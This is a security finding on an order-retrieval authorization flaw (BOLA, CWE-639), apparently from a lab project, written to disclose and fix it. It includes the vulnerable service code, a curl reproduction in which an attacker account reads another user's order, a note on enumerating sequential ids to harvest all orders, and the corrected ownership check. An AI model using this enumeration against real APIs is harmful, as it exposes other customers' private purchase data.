# Broken Object Level Authorization (BOLA) in Order Retrieval

## Remediation Status

**FIXED** on branch `fix/security-vulnerabilities`
(`app/services/order_service.py::OrderService.get_order()`) by restoring
the ownership/role check described in [Mitigation](#mitigation) below.
`GET /api/v1/orders/{order_id}` now returns `403 Forbidden` for any
non-owner, non-admin caller. The rest of this document is left exactly as
originally written, describing the vulnerability as it existed, since
that's the useful record for understanding what went wrong and why the
fix works. Regression coverage: `tests/security/test_bola.py` and
`tests/test_orders.py::test_user_cannot_view_others_order`.

No automated scanner in this pipeline (Semgrep, Trivy, Gitleaks, ZAP) ever
had visibility into this specific finding — it's a business-logic
authorization gap, exactly the blind spot documented in
[docs/security-pipeline.md](../security-pipeline.md). Their scan output
is therefore unchanged by this fix; the tests above are the actual proof
of remediation.

## Description

The order retrieval endpoint returns any order by its numeric id without
verifying that the requesting user actually owns that order (or holds an
admin role). Because order ids are sequential integers, any authenticated
user can read any other customer's order — including the products
purchased, quantities, unit prices, and total amount — simply by changing
the id in the request.

## Affected Endpoint

```
GET /api/v1/orders/{order_id}
```

- Router: [app/api/v1/orders.py](../../app/api/v1/orders.py)
- Vulnerable logic: [app/services/order_service.py](../../app/services/order_service.py) —
  `OrderService.get_order()`

## OWASP Classification

- **OWASP API Security Top 10 (2023): API1:2023 — Broken Object Level Authorization**
- **OWASP Top 10 (2021): A01:2021 — Broken Access Control**

## CWE

- **CWE-639**: Authorization Bypass Through User-Controlled Key
- Related: **CWE-284**: Improper Access Control

## Attack Scenario

1. User A registers, logs in, adds a product to their cart, and checks out.
   This creates `Order` with `id=1` belonging to User A.
2. User B (an unrelated, unprivileged account) registers and logs in.
3. User B sends `GET /api/v1/orders/1` using their own valid JWT.
4. The API returns HTTP 200 with User A's full order — products, quantities,
   prices, and total — even though User B has no relationship to that order.
5. Because ids are sequential, User B (or an automated script) can iterate
   `GET /api/v1/orders/1`, `/2`, `/3`, ... to harvest every order placed in
   the system, including other customers' purchasing patterns.

## Vulnerable Behavior

```python
# app/services/order_service.py
def get_order(self, order_id: int, requesting_user_id: int, requesting_user_role: UserRole) -> Order:
    order = self.order_repo.get_by_id(order_id)
    if not order:
        raise NotFoundError("Order not found")
    # No check that order.user_id == requesting_user_id (or role == ADMIN)
    return order
```

The endpoint receives the caller's identity (`requesting_user_id`,
`requesting_user_role`) but never uses it to authorize access to the
specific object being requested — only existence is checked.

## Reproduction

```bash
BASE=http://localhost:8000/api/v1

# 1. User A: register, login, buy something
curl -s -X POST $BASE/auth/register -H "Content-Type: application/json" \
  -d '{"email":"victim@lab.com","full_name":"Victim","password":"VictimPass123"}' > /dev/null
VICTIM_TOKEN=$(curl -s -X POST $BASE/auth/login -d "username=victim@lab.com&password=VictimPass123" \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['access_token'])")

# (assumes a product with id=1 already exists — see README for admin setup)
curl -s -X POST $BASE/cart/items -H "Authorization: Bearer $VICTIM_TOKEN" -H "Content-Type: application/json" \
  -d '{"product_id": 1, "quantity": 1}' > /dev/null
ORDER_ID=$(curl -s -X POST $BASE/orders -H "Authorization: Bearer $VICTIM_TOKEN" \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['id'])")

# 2. User B (attacker): register, login
curl -s -X POST $BASE/auth/register -H "Content-Type: application/json" \
  -d '{"email":"attacker@lab.com","full_name":"Attacker","password":"<TEST_PASSWORD>"}' > /dev/null
ATTACKER_TOKEN=$(curl -s -X POST $BASE/auth/login -d "username=attacker@lab.com&password=<TEST_PASSWORD>" \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['access_token'])")

# 3. Attacker reads the victim's order
curl -s $BASE/orders/$ORDER_ID -H "Authorization: Bearer $ATTACKER_TOKEN"
# -> HTTP 200 with the victim's full order data
```

Automated reproduction: `tests/security/test_bola.py`.

## Expected Secure Behavior

- The order owner (`order.user_id == requesting_user_id`) receives `200 OK`
  with the order.
- A user with `role == admin` receives `200 OK` with any order (legitimate
  administrative access).
- Any other authenticated user receives `403 Forbidden` (or `404 Not Found`,
  to avoid confirming the order's existence).

## Mitigation

Restore an explicit object-level ownership check before returning the
resource:

```python
def get_order(self, order_id: int, requesting_user_id: int, requesting_user_role: UserRole) -> Order:
    order = self.order_repo.get_by_id(order_id)
    if not order:
        raise NotFoundError("Order not found")
    if requesting_user_role != UserRole.ADMIN and order.user_id != requesting_user_id:
        raise ForbiddenError("Not enough permissions to view this order")
    return order
```

Beyond this single endpoint:

- Treat object-level authorization as mandatory on every endpoint that
  accepts a resource id from client input, not just this one.
- Prefer centralizing ownership checks (e.g., a reusable policy/dependency)
  over re-implementing the same `if` in every service method, to avoid this
  regressing silently elsewhere.
- Add regression tests per resource type (orders, cart items, etc.) that
  assert a non-owner gets `403`/`404`, so a future refactor cannot
  reintroduce this silently.
